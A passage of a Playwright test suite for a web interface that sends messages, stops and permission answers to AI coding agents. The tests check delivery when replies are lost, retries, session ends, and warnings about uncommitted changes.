        if(!post && path.endsWith(one.id)) {await route.abort(); return true;} if(!path.endsWith('/orders')) return;
        if(body.text==='First') {if(firsts()===1) await route.abort(); else if(then==='busy') await route.fulfill({status:503,headers:{'retry-after':'1'},json:{code:'busy',message:'busy'}}); else await refuse('too_much','Too much at once.'); return true;}
        if(++stops===1) {await halt; if(then==='the stop is lost') {await route.abort(); return true;}}}}, {page,close,show,field,stop,enter,home,row} = await open(s); let stops = 0; await show('One');
      const box = page.locator('.failed'), again = button(page,'Try again'); await field.fill('First'); await field.press('Enter'); await expect(box).toContainText('nobody knows whether this arrived');
      if(then==='busy' || then==='refused') {await again.click(); await expect.poll(firsts).toBe(2);}
      else {
        await stop.click(); await expect.poll(()=>stops).toBe(1); await again.click(); await expect(box).toHaveCount(0); await expect(page.getByText('It is sent when your stop has arrived')).toBeVisible();
        if(then==='the session ends') {s.session = false; await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:12000}); sayHalt(); await enter();}
        else sayHalt();
      }
      await expect(box).toContainText(/nobody knows whether (this|it) arrived/i); await expect(box).not.toContainText('not sent'); await home(); await expect(row('One')).toContainText('Your message may not have arrived'); await close();
    }
  },
  async 'a message that may have arrived is not called "not sent" by another stop'() {
    // Its reply is lost after the owner stopped, so the page stops once more, slowly. "Try again" waits for that. Then the owner stops again.
    let stops = 0; const [first,sayFirst] = gate(), [slow,release] = gate(), one = working(), s = {threads:[one],hook:async({path,body,post,route})=>{
      if(!post && stops && path.endsWith(one.id)) {await route.abort(); return true;} if(!path.endsWith('/orders')) return;
      if(body.kind==='INTERRUPT' && ++stops>1) await slow; if(body.text==='First') {await first; await route.abort(); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>stops).toBe(1); one.state = 'WORKING'; sayFirst(); await expect.poll(()=>stops).toBe(2);
    await button(page,'Try again').click(); await expect(page.locator('.failed')).toHaveCount(0); await stop.click(); await expect.poll(()=>stops).toBe(3);
    await expect(page.locator('.failed')).toContainText('nobody knows whether this arrived'); release(); await close();
  },
  async 'a message that the server does not have has no doubt left'() {
    // The first reply is lost. At the second try, the server says that no program runs, so it cannot have the message. Then the start is refused, or the order after it.
    for(const starts of [false,true]) {
      let tries = 0; const one = working(), s = {threads:[one],hook:async({path,post,route,refuse})=>{
      if(!post && tries && path.endsWith(one.id)) {await route.abort(); return true;} if(path.endsWith('/run')) {if(starts) return; await refuse('too_much','Too much at once.'); return true;}
      if(path.endsWith('/orders')) {if(++tries===1) await route.abort(); else await refuse(tries===2 ? 'thread_not_running' : 'too_much','Too much at once.'); return true;}}}, box = page => page.locator('.failed');
      const {page,close,show,field} = await open(s); await show('One'); await field.fill('First'); await field.press('Enter'); await expect(box(page)).toContainText('nobody knows'); await button(page,'Try again').click(); await expect(box(page)).toContainText('Too much at once.'); await expect(box(page)).not.toContainText(/nobody knows/i); await close();
    }
  },
  async 'what arrived stays in the history when the owner stops again and presses "Change it"'() {
    // First arrives, but its reply is lost, so the page stops once more. That stop is slow. "Try again", another message, a third stop, "Change it".
    let stops = 0, down = false; const [first,sayFirst] = gate(), [slow,release] = gate(), one = working(), s = {threads:[one],entries:{[one.id]:[]},hook:async({path,body,post,route})=>{
      if(!post && down && path.endsWith(one.id)) {await route.abort(); return true;} if(!path.endsWith('/orders')) return; if(body.kind==='INTERRUPT' && ++stops>1) await slow;
      if(body.text==='First') {await first; down = true; s.entries[one.id].push(told(1,'First','DONE',null,{order:body.kind,order_id:body.order_id})); one.events = 1; await route.abort(); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>stops).toBe(1); one.state = 'WORKING'; sayFirst(); await expect.poll(()=>stops).toBe(2);
    await button(page,'Try again').click(); await expect(page.getByText('It is sent when your stop has arrived')).toBeVisible(); down = false; await expect(page.getByText('It is sent when your stop has arrived')).toHaveCount(0);  // The history can be read again, and has it.
    await expect(stop).toBeVisible(); await field.fill('Second'); await field.press('Enter'); await stop.click(); await button(page,'Change it').click(); await expect(field).toHaveValue('Second'); release();
    await sleep(300); await field.press('Enter'); await expect.poll(()=>s.orders.filter(({text})=>text).map(({text})=>text)).toEqual(['First','Second']); await close();
  },
  async 'the reply of an older stop does not let words go before the newer one'() {
    const [first,sayFirst] = gate(), [older,sayOlder] = gate(), [newer,sayNewer] = gate(), s = {threads:[working()],hook:async({path,body})=>{
      if(!path.endsWith('/orders')) return; if(body.text==='First') await first; if(body.kind==='INTERRUPT') await (s.orders.length===2 ? older : newer);}}, {page,close,show,field,stop} = await open(s); await show('One');
    await field.fill('First'); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await stop.click(); await expect.poll(()=>s.orders.length).toBe(2); sayFirst(); await expect.poll(()=>s.orders.length).toBe(3);
    sayOlder(); await sleep(300); await field.fill('Instead'); await field.press('Enter'); await sleep(400); assert.equal(s.orders.length,3); sayNewer(); await expect.poll(()=>s.orders.length).toBe(4); assert.equal(s.orders[3].text,'Instead'); await close();
  },
  async 'what is written after a stop is not sent when nobody knows whether the stop arrived'() {
    const [closed,release] = gate(), s = {threads:[working()],hook:async({path,body,route})=>{if(path.endsWith('/orders') && body.kind==='INTERRUPT') {await closed; await route.abort(); return true;}}}, {page,close,show,field,stop} = await open(s); await show('One');
    await stop.click(); await expect.poll(()=>s.orders.length).toBe(1); await field.fill('Instead'); await field.press('Enter'); await sleep(200); release();
    await expect(page.locator('.failed')).toContainText('nobody knows whether your stop arrived'); await sleep(300); assert.equal(s.orders.length,1);
    await button(page,'Try again').click(); await expect.poll(()=>s.orders.length).toBe(2); assert.equal(s.orders[1].text,'Instead'); await close();
  },
  async '"Change it" does not bring back what the history already has'() {
    // The first arrives and stands in the history, but its reply is lost. The second was not sent.
    const [closed,release] = gate(), one = working(), s = {threads:[one],entries:{[one.id]:[]},hook:async({path,body,route})=>{
      if(!path.endsWith('/orders') || s.orders.length>1) return; s.entries[one.id].push(told(1,body.text,'DONE',null,{order:body.kind,order_id:body.order_id})); one.events = 1; await closed; await route.abort(); return true;}};
    const {page,close,show,field,stop} = await open(s); await show('One'); for(const text of ['First','Second']) {await field.fill(text); await field.press('Enter');}
    await expect(page.locator('.yours')).toHaveCount(2); await expect(page.getByText('Sending…')).toHaveCount(0,{timeout:4000}); await stop.click();
    // It is pressed again and again, so also in the first moment after the reply was lost.
    await expect(button(page,'Change it')).toBeVisible(); await page.evaluate(()=>{const again = setInterval(()=>{if(document.querySelector('.talk .bar textarea').value) clearInterval(again); else [...document.querySelectorAll('button')].find(({innerText})=>innerText==='Change it')?.click();},1);});
    release(); await expect(field).not.toHaveValue(''); await expect(field).toHaveValue('Second'); await close();
  },
  async 'a message of its own goes with a no, once, and what is written meanwhile stays'() {
    // The server has stored the no, but its reply comes after the next overview. So the question is gone first.
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await closed; s.waiting = [asked];}}};
    const {page,close,show,instead,field} = await open(s); await show('One'); await instead.fill('Use the test copy'); await sleep(1100); await instead.press('Enter'); await expect(field).toBeFocused(); await expect(field).toHaveValue(''); await expect(page.getByText('It is sent when your “no” has arrived')).toBeVisible();
    await field.press('Enter'); await field.pressSequentially('and never touch production'); await sleep(600); assert.equal(s.orders.length,0); release();
    await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['Use the test copy']); await expect(field).toHaveValue('and never touch production'); await sleep(300); assert.equal(s.orders.length,1); await close();
  },
  async 'a no that did not arrive gives its words back, before the new ones'() {
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,refuse})=>{if(path.endsWith('/decision')) {await closed; await refuse('thread_policy_changed','Your settings changed.'); return true;}}}, {page,close,show,instead} = await open(s);
    await show('One'); await instead.fill('First'); await sleep(1100); await instead.press('Enter'); await expect(instead).toHaveValue(''); await instead.pressSequentially('Second'); release(); await expect(page.getByRole('alert')).toContainText('Your settings changed.'); await expect(instead).toHaveValue('First\n\nSecond'); assert.equal(s.orders.length,0); await close();
  },
  async 'a no that did not arrive gives back what was written after it, too'() {
    for(const lost of [false,true]) {
      const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,refuse,route})=>{if(path.endsWith('/decision')) {await closed; if(lost) await route.abort(); else await refuse('request_not_waiting','Too late.'); return true;}}}, {page,close,show,instead,field} = await open(s);
      await show('One'); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(field).toBeFocused({timeout:9000});
      await field.fill('Then run the tests'); await field.press('Enter'); await field.pressSequentially('And'); await expect(page.locator('.yours')).toHaveCount(2); release();
      // Nothing goes out without the words before it. The owner has all of it in the field, and sends it as one.
      await expect(field).toHaveValue('Use the copy\n\nThen run the tests\n\nAnd'); await expect(page.locator('.yours')).toHaveCount(0); await sleep(2500); assert.deepEqual(s.orders,[]); await field.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); await close();
    }
  },
  async 'to change an earlier message does not take the words of a no that is on its way'() {
    const [closed,release] = gate(), one = working({title:'One'}), s = {threads:[one]}; let limit = true; s.hook = async({path,refuse})=>{if(limit && path.endsWith('/orders')) {await refuse('limit','The limit is reached.'); return true;} if(path.endsWith('/decision')) await closed;};
    const {page,close,show,field,instead} = await open(s); await show('One'); await field.fill('Earlier'); await field.press('Enter'); await expect(page.locator('.failed')).toBeVisible(); await sleep(5200);
    const asked = wish(one); s.waiting = [asked]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect(instead).toBeVisible({timeout:9000}); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); limit = false; s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0});
    await field.fill('Then run the tests',{timeout:9000}); await field.press('Enter');  // It stays behind the words of the no.
    await button(page,'Change it').click(); await expect(field).toHaveValue('Earlier'); await field.press('Enter'); await sleep(500); assert.equal(s.orders.length,1); s.waiting = [asked]; release(); await expect.poll(()=>s.orders.slice(1).map(({text})=>text)).toEqual(['Use the copy','Then run the tests','Earlier']); await close();
  },
  async 'after a stop, the words of a no that is on its way can be changed at once'() {
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await closed;}}}, {page,close,show,instead,stop,field} = await open(s);
    await show('One'); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); await stop.click(); await button(page,'Change it').click(); await expect(field).toHaveValue('Use the copy'); await expect(page.locator('.yours')).toHaveCount(0);
    s.waiting = [asked]; release(); await sleep(600); assert.deepEqual(s.orders.map(({kind})=>kind),['INTERRUPT']); await expect(field).toHaveValue('Use the copy'); await close();
  },
  async 'when the session ends, the words of a no go back with what waited behind them'() {
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,refuse})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await closed; s.session = false; await refuse('unauthorized','unauthorized',401); return true;}}}, {page,close,show,instead,field,enter} = await open(s);
    await show('One'); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); await expect(field).toBeFocused({timeout:9000}); await page.keyboard.type('Then delete the originals'); await page.keyboard.press('Enter'); await page.keyboard.type('And'); release();
    await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:9000}); s.hook = undefined; await enter(); await expect(field).toHaveValue('Use the copy\n\nThen delete the originals\n\nAnd'); await expect(page.locator('.yours')).toHaveCount(0); await expect(page.locator('.failed')).toHaveCount(0); await sleep(300); assert.deepEqual(s.orders,[]); await close();
  },
  async 'after a stop, the words of a no can still be sent'() {
    for(const over of [false,true]) {  // Also when the session ends before the no has its answer.
      const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,refuse})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await closed; if(over) s.session = false; await refuse(...(over ? ['unauthorized','unauthorized',401] : ['request_not_waiting','Too late.'])); return true;}}}, {page,close,show,instead,stop,enter} = await open(s);
      await show('One'); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); await stop.click(); await sleep(200); release(); if(over) {await expect(page.getByText('Your session has ended.')).toBeVisible(); s.hook = undefined; await enter();}
      await expect(page.locator('.failed')).toContainText('because you stopped the work first'); await sleep(300); await button(page,'Try again').click(); await expect.poll(()=>s.orders.map(({kind,text})=>kind==='INTERRUPT' ? kind : text)).toEqual(['INTERRUPT','Use the copy']); await close();
    }
  },
  async 'what is written after a no waits for it'() {
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path})=>{if(path.endsWith('/decision')) await closed;}}, {page,close,show,instead,field} = await open(s); await show('One'); await instead.fill('First'); await sleep(1100); await instead.press('Enter');
    s.waiting = []; await expect(field).toBeFocused({timeout:9000}); await page.keyboard.type('Second'); await page.keyboard.press('Enter'); await sleep(400); assert.deepEqual(s.orders,[]); s.waiting = [asked]; release(); await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['First','Second']); await close();
  },
  async 'words about a question come back with it, and not as a message'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,instead,field,home} = await open(s); await show('One'); await instead.fill('Use the copy'); await home(); await show('One'); await expect(instead).toHaveValue('Use the copy'); await sleep(5200); await home(); await show('One'); await expect(instead).toHaveValue('Use the copy');
    await sleep(1100); await instead.press('Enter'); await expect.poll(()=>s.orders.length).toBe(1); assert.deepEqual(s.decisions.map(([,allow])=>allow),[false]);
    // Words that were written as a message stay one.
    const [other,wants] = waitsFor('Two'), t = {threads:[other]}; other.state = 'WORKING'; other.waiting_requests = 0; const next = await open(t); await next.show('Two'); await next.field.fill('And the tests'); await next.home(); t.waiting = [wants]; Object.assign(other,{state:'NEEDS_YOU',waiting_requests:1}); await expect(next.row('Two')).toContainText('Codex wants to run a command',{timeout:9000});
    await next.show('Two'); await expect(next.field).toHaveValue('And the tests'); await expect(button(next.page,'Look at it')).toBeVisible();
    await next.field.fill(''); await sleep(5600); await expect(button(next.page,'Look at it')).toBeVisible(); await next.close(); await close();  // It waits until the owner opens it.
  },
  async 'words belong to the question they were written about, and a message to none'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), next = wish(one,{command:'make deploy'}), s = {threads:[one],waiting:[first]}, {page,close,show,instead,field,home} = await open(s), look = button(page,'Look at it'); await show('One'); await instead.fill('Use the copy'); await home();
    s.waiting = [next]; await expect(page.locator('.row code')).toHaveText('make deploy',{timeout:9000}); await show('One'); await expect(look).toBeVisible(); await expect(field).toHaveValue('Use the copy'); await sleep(500); await expect(page.locator('.question')).toHaveCount(0);
    // What was written about a question that is over and then changed in the conversation is a message.
    await look.click(); await expect(instead).toHaveValue('Use the copy'); await instead.fill('About it'); s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(field).toBeVisible({timeout:9000}); await field.fill('For later');
    s.waiting = [next]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect(look).toBeVisible({timeout:9000}); await home(); await show('One'); await expect(look).toBeVisible(); await expect(field).toHaveValue('For later'); await close();
  },
  async 'new work says which changes of the owner it does not have'() {
    const s = {running:0,threads:[thread({title:'Old'})],open_changes:['src/tax.ts','new\u202Edir/'],more_changes:true}, {page,close,fresh,row,home} = await open(s), part = page.locator('.unseen'), hint = page.getByText('It does not see changes that you have not committed.');
    const begin = async words => {const before = s.orders.length; await fresh.fill(words); await fresh.press('Enter'); await expect.poll(()=>s.orders.length).toBe(before+1); await expect(page.getByText(`“${words}” is with Codex.`)).toBeVisible();};
    await begin('One'); await expect(hint).toBeVisible(); await row('One').click(); await expect(part.locator('summary')).toHaveText('Some of your changes were not committed'); await expect(page.locator('.talk>header .unseen')).toHaveCount(1);  // It stays in view above a long history.
    await expect(part.getByText('src/tax.ts')).toBeHidden(); await part.locator('summary').click(); await expect(part.getByRole('listitem')).toHaveText(['src/tax.ts','new\u27e8U+202E\u27e9dir/']); await expect(part).toContainText('these changes were not committed, and there were more:'); await expect(part).toContainText('start this again as new work');
    await page.keyboard.press('Escape'); await row('Old').click(); await expect(page.getByRole('heading',{name:'Old'})).toBeVisible(); await expect(part).toHaveCount(0);  // It belongs to its work, and waits there.
    await home(); await row('One').click(); await part.locator('summary').click(); await sleep(500); await button(page,'OK').click(); await expect(part).toHaveCount(0,{timeout:600}); await home(); await expect(hint).toHaveCount(0);
    // With twenty names, OK can still be reached in a low window.
    s.open_changes = Array.from({length:20},(_,at)=>`src/${at}.ts`); await begin('Many'); await row('Many').click(); await page.setViewportSize({width:800,height:360}); await page.getByText('About this work').click(); await expect(button(page,'Close')).toBeVisible(); await page.getByText('About this work').click(); await part.locator('summary').click(); await button(page,'OK').click({timeout:2000}); await expect(part).toHaveCount(0); await page.setViewportSize({width:1280,height:820}); await home();
    // Both parts above the history cannot be open at once.
    await begin('Both'); await row('Both').click(); await page.getByText('About this work').click(); await expect(page.getByText('It works in a copy, not in your folder')).toBeVisible(); await part.locator('summary').click(); await expect(page.getByText('It works in a copy, not in your folder')).toBeHidden(); await expect(part.getByRole('listitem').first()).toBeVisible(); await home();
    // Work whose files were deleted cannot go on, so it needs none of the changes.
    s.open_changes = ['a']; await begin('Gone'); await row('Gone').click(); await expect(part).toHaveCount(1); Object.assign(s.threads[0],{state:'CLOSED',can_start:true}); s.files[s.threads[0].id] = 'GONE'; await expect(page.getByText('The files of this work were deleted')).toBeVisible({timeout:15000}); await expect(part).toHaveCount(0); await home();
    // Nobody knows, also because the answer is a strange one: that is said too, without a list.
    for(const [words,odd] of [['Two',null],['Odd','a']]) {s.open_changes = odd; s.more_changes = false; await begin(words); await expect(hint).toHaveCount(0); await row(words).click(); await expect(part.locator('summary')).toHaveText('Codex may not see all of your changes'); await expect(part).toContainText('could not find out'); await expect(part.getByRole('listitem')).toHaveCount(0); await home();}
    // Everything is committed.
    s.open_changes = []; await begin('Three'); await expect(hint).toHaveCount(0); await row('Three').click(); await expect(page.getByRole('heading',{name:'Three'})).toBeVisible(); await expect(part).toHaveCount(0); await close();
  },
  async 'new work whose first answer was lost says what it knows about changes that are missing'() {
    let way = 'request'; const s = {running:0,open_changes:['a'],hook:async({path,post,body,route,refuse})=>{
      if(!post || !way || path!=='/v1/agents/threads') return false; const how = way; way = '';
      if(how==='refused') {await refuse('limit','The limit is reached.'); return true;}
      if(how==='reply') s.threads.unshift(thread({id:body.thread_id,title:body.title,state:'CLOSED',started:false,can_start:true,events:0})); await route.abort(); return true;}}, {page,close,fresh,row,home} = await open(s), part = page.locator('.unseen'), hint = page.getByText('It does not see changes that you have not committed.');
    for(const [now,words] of [['request','One'],['refused','Two']]) {  // The server did not get it, so the second try asks again.
      way = now; await home(); await fresh.fill(words); if(now==='request') await page.getByLabel('Folder of your project').fill('~/ledger'); await fresh.press('Enter'); await expect(row(words)).toContainText(now==='request' ? 'may not have arrived' : 'was not sent'); await expect(hint).toHaveCount(0);
      await row(words).click(); await expect(part).toHaveCount(0); await button(page,'Try again').click(); await expect(part.locator('summary')).toHaveText('Some of your changes were not committed');}
    // By the second try, everything is committed.
    way = 'request'; s.open_changes = []; await home(); await fresh.fill('Clean'); await fresh.press('Enter'); await row('Clean').click(); await button(page,'Try again').click(); await expect.poll(()=>s.orders.length).toBe(3); await sleep(300); await expect(part).toHaveCount(0); s.open_changes = ['a'];
    // The server had made it, and the list names it. So nobody asks again.
    way = 'reply'; await home(); await fresh.fill('Three'); await fresh.press('Enter'); await expect.poll(()=>s.threads.length).toBe(4); await row('Three').click(); await expect(part.locator('summary')).toHaveText('Codex may not see all of your changes',{timeout:9000});
    await button(page,'Try again').click(); await expect.poll(()=>s.orders.length).toBe(4); assert.equal(s.begun.length,7); await expect(part.locator('summary')).toHaveText('Codex may not see all of your changes');
    // It is made, but its agent could not start. The page says only that. The copy can still get what is committed now.
    s.hook = async({path,refuse})=>{if(path.endsWith('/run')) {await refuse('limit','The limit is reached.'); return true;}}; await home(); await fresh.fill('Four'); await fresh.press('Enter'); await expect(page.getByText('“Four” was not sent.')).toBeVisible(); await expect(hint).toHaveCount(0); await close();
  },
  async 'what new work does not have is still said after the end of a session, and after a logout no more'() {
    for(const out of [false,true]) {
      const s = {open_changes:['secret-plan.md']}, {page,close,fresh,row,home,enter} = await open(s), part = page.locator('.unseen');
      await fresh.fill('One'); await page.getByLabel('Folder of your project').fill('~/ledger'); await fresh.press('Enter'); await row('One').click(); await expect(part).toHaveCount(1); await home();
      if(out) {await page.getByRole('button',{name:'Settings'}).click(); await page.getByRole('button',{name:'Log out'}).click();} else s.session = false;
      await expect(page.getByText(out ? 'You are logged out.' : 'Your session has ended.')).toBeVisible({timeout:12000}); await enter(); await row('One').click(); await expect(page.getByRole('heading',{name:'One'})).toBeVisible(); await expect(part).toHaveCount(out ? 0 : 1);
      if(!out) {await part.locator('summary').click(); await expect(part.getByRole('listitem')).toHaveText(['secret-plan.md']);} await close();}
  },
  async 'other new work that is being written stays as it is'() {
    const s = {agents:two,threads:[thread({folder:'/home/me/site',agent:'claude-code'})],hook:async({path,post,refuse})=>{if(post && path==='/v1/agents/threads') {await refuse('not_a_project','This is not a project.'); return true;}}}, {page,close,fresh,row} = await open(s), project = page.getByLabel('Project',{exact:true}), agent = page.getByLabel('AI',{exact:true}), change = button(page,'Change it');
    await agent.selectOption('codex'); await project.selectOption(''); await page.getByLabel('Folder of your project').fill('~/wrong'); await fresh.fill('Private: the salaries'); await fresh.press('Enter'); await expect(row('Private')).toContainText('was not sent');
    await agent.selectOption('claude-code'); await project.selectOption('/home/me/site'); assert.deepEqual(await project.locator('option').allInnerTexts(),['site','Another folder…']); await fresh.fill('Write a post'); await row('Private').click(); await shut(change); await change.click({force:true}); await expect(page.getByText('You are writing other new work.')).toBeVisible(); await page.keyboard.press('Escape');
    await expect(fresh).toHaveValue('Write a post'); await expect(project).toHaveValue('/home/me/site'); await expect(agent).toHaveValue('claude-code'); await fresh.fill(''); await row('Private').click(); await change.click(); await expect(fresh).toHaveValue('Private: the salaries'); await expect(agent).toHaveValue('codex'); await expect(page.getByLabel('Folder of your project')).toHaveValue('~/wrong'); await close();
  },
  async 'a message can be changed while new work is written, and a space is no new work'() {
    const one = working({title:'One'}), s = {threads:[one],hook:async({path,post,refuse})=>{if(path.endsWith('/orders') || (post && path==='/v1/agents/threads')) {await refuse('limit','The limit is reached.'); return true;}}}, {page,close,show,field,home,fresh,row} = await open(s), change = button(page,'Change it');
    await show('One'); await field.fill('More'); await field.press('Enter'); await expect(change).toBeVisible(); await home(); await fresh.fill('Private'); await fresh.press('Enter'); await expect(row('Private')).toContainText('was not sent'); await fresh.fill('Other work'); await show('One'); await change.click(); await expect(field).toHaveValue('More');
    await home(); await fresh.fill(' '); await show('Private'); await change.click(); await expect(fresh).toHaveValue('Private'); await close();
  },
  async 'to change a message takes back what waited behind it, too'() {
    const [closed,release] = gate(); let refused = true; const s = {threads:[thread({title:'Other'})],hook:async({path,refuse})=>{if(refused && path==='/v1/agents/threads') {await closed; await refuse('agent_project_not_usable','This is not a project.'); return true;}}};
    const {page,close,fresh,row,field} = await open(s); await fresh.fill('Do it'); await fresh.press('Enter'); await row('Do it').click(); await field.fill('And test it'); await field.press('Enter'); release();
    await button(page,'Change it').click(); await expect(fresh).toHaveValue('Do it\n\nAnd test it'); await expect(row('Do it')).toHaveCount(0); refused = false; await close();
    const other = {threads:[thread()],hook:async({path,refuse})=>{if(path.endsWith('/orders') && other.orders.length===1) {await sleep(200); await refuse('limit','The limit is reached.'); return true;}}}, next = await open(other); await next.show('One');
    for(const text of ['First','Second']) {await next.field.fill(text); await next.field.press('Enter');} await button(next.page,'Change it').click(); await expect(next.field).toHaveValue('First\n\nSecond'); await expect(next.page.locator('.yours')).toHaveCount(0); await next.field.press('Enter'); await expect.poll(()=>other.orders.length).toBe(2); assert.equal(other.orders[1].text,'First\n\nSecond'); await next.close();
  },
  async 'new work goes only to the AI that the owner had before their eyes'() {
    const s = {agents:structuredClone(two),threads:[thread({folder:'/home/me/ledger'})]}, {page,close,fresh} = await open(s), ai = page.getByLabel('AI',{exact:true}), go = button(page,'Start');
    await ai.selectOption('codex'); await fresh.fill('For OpenAI'); s.agents[1].reason = 'agent_unavailable'; await expect(page.getByText('Codex cannot be used now. Choose another AI, or wait.')).toBeVisible(); await expect(ai).toHaveValue('codex'); await expect(go).toBeDisabled(); await fresh.press('Enter'); await sleep(200); assert.equal(s.begun.length,0);
    s.agents[1].reason = ''; await expect(go).toBeEnabled(); await fresh.press('Enter'); await expect.poll(()=>s.begun.map(({agent})=>agent)).toEqual(['codex']); await close();
    // Whoever has begun to write has seen the first one, although they did not choose it. Without any AI the words stay.
    const other = {agents:structuredClone(two),threads:[thread()]}, next = await open(other); await next.fresh.pressSequentially('Go'); other.agents[0].reason = 'agent_unavailable'; await expect(next.page.getByText('Claude Code cannot be used now.')).toBeVisible();
    other.agents[1].reason = 'agent_unavailable'; await expect(next.page.getByText('Your words stay here until it can.')).toBeVisible(); await next.fresh.pressSequentially(' on'); await expect(next.fresh).toHaveValue('Go on'); await next.close();
  },
  async 'whoever types a folder keeps the AI that stood below it'() {
    const s = {threads:[],agents:[{agent:'claude-code',reason:'agent_unavailable'},{agent:'codex',reason:''}]}, {page,close,fresh} = await open(s); await page.getByLabel('Folder of your project').fill('~/mine'); s.agents = two; await expect(page.locator('select#agent')).toHaveValue('codex',{timeout:15000});
    await fresh.fill('Add dark mode'); await fresh.press('Enter'); await expect.poll(()=>s.begun.map(({agent,folder})=>[agent,folder])).toEqual([['codex','~/mine']]); await close();
  },
  async 'new work goes only to the project that the owner had before their eyes'() {
    const [closed,release] = gate(), s = {running:1,threads:[thread({folder:'/home/me/old'})],hook:async({path,body,refuse})=>{
      if(path!=='/v1/agents/threads') return; if(body.folder==='~/legder') {await refuse('agent_project_not_usable','This is not a project.'); return true;} if(body.folder==='~/slow') await closed;}};
    const {page,close,fresh} = await open(s), project = page.getByLabel('Project',{exact:true}), start = async (folder, text) => {await project.selectOption('Another folder…'); await page.getByLabel('Folder of your project').fill(folder); await fresh.fill(text); await fresh.press('Enter');};
    // Another tab begins work elsewhere while the owner writes here.
    await fresh.pressSequentially('One'); s.threads.push(thread({folder:'/home/me/elsewhere',created_at:new Date(Date.now()+60000).toISOString()})); await sleep(2300); await expect(project).toHaveValue('/home/me/old'); await fresh.press('Enter'); await expect.poll(()=>s.begun.at(-1)?.folder).toBe('/home/me/old');
    await start('~/legder','Two'); await start('~/ledger','Three'); await expect(project).toHaveValue('/home/me/ledger'); await sleep(700); await fresh.fill('Four'); await expect(project).toHaveValue('/home/me/ledger'); await fresh.press('Enter'); await expect.poll(()=>s.begun.at(-1).title).toBe('Four'); assert.equal(s.begun.at(-1).folder,'/home/me/ledger');
    // Two new projects at the same time, the first one slow. Each message arrives at its own work.
    await start('~/slow','Five'); await start('~/fast','Six'); await expect(project).toHaveValue('/home/me/fast'); release(); await sleep(2500); await expect(project).toHaveValue('/home/me/fast'); await fresh.fill('Seven'); await fresh.press('Enter');
    await expect.poll(()=>s.orders.length).toBe(6); const of = text => {const {thread_id,folder} = s.begun.find(({title})=>title===text); return [s.orders.filter(({thread})=>thread===thread_id).map(({text})=>text),folder];}; assert.deepEqual([of('Five'),of('Six'),of('Seven')],[[['Five'],'~/slow'],[['Six'],'~/fast'],[['Seven'],'/home/me/fast']]); await close();
  },
  async 'a program that runs already, or has just ended, takes the message all the same'() {
    const one = thread({can_start:true,state:'CLOSED'}), s = {threads:[one],hook:async({path,refuse})=>{if(path.endsWith('/run') && s.runs.length===1) {Object.assign(one,{can_start:false,state:'IDLE'}); await refuse('thread_already_running'); return true;}}};
    const {page,close,show,field} = await open(s); await show('One'); await field.fill('Go on'); await field.press('Enter'); await expect.poll(()=>s.orders.map(({kind})=>kind)).toEqual(['MESSAGE']); await expect(page.locator('.failed')).toHaveCount(0); await close();
    const ends = working(), other = {threads:[ends],hook:async({path,refuse})=>{if(path.endsWith('/orders') && other.orders.length===1) {Object.assign(ends,{can_start:true,state:'CLOSED'}); await refuse('thread_not_running'); return true;}}}, next = await open(other);
    await next.show('One'); await next.field.fill('Go on'); await next.field.press('Enter'); await expect.poll(()=>other.orders.map(({kind})=>kind)).toEqual(['STEER','MESSAGE']); assert.equal(other.runs.length,1); assert.equal(other.orders[0].order_id,other.orders[1].order_id); await expect(next.page.locator('.failed')).toHaveCount(0); await next.close();
  },
  async 'when only the answer was lost, the page finds out that the message arrived'() {
    let late = true; const s = {threads:[thread({title:'Other'})],hook:async({path,route,body})=>{if(path.endsWith('/orders') && s.orders.length===1) {const one = s.threads[0]; if(!late) s.entries[one.id] = [told(1,body.text,'DONE',null,{order_id:body.order_id})]; one.state = 'WORKING'; await route.abort(); return true;}}};
    const {page,close,fresh,row} = await open(s); await fresh.fill('Deploy it'); await fresh.press('Enter'); await expect(row('Deploy it')).toContainText('Your message may not have arrived'); await expect(page.getByText('Nobody knows whether “Deploy it” arrived.')).toBeVisible();
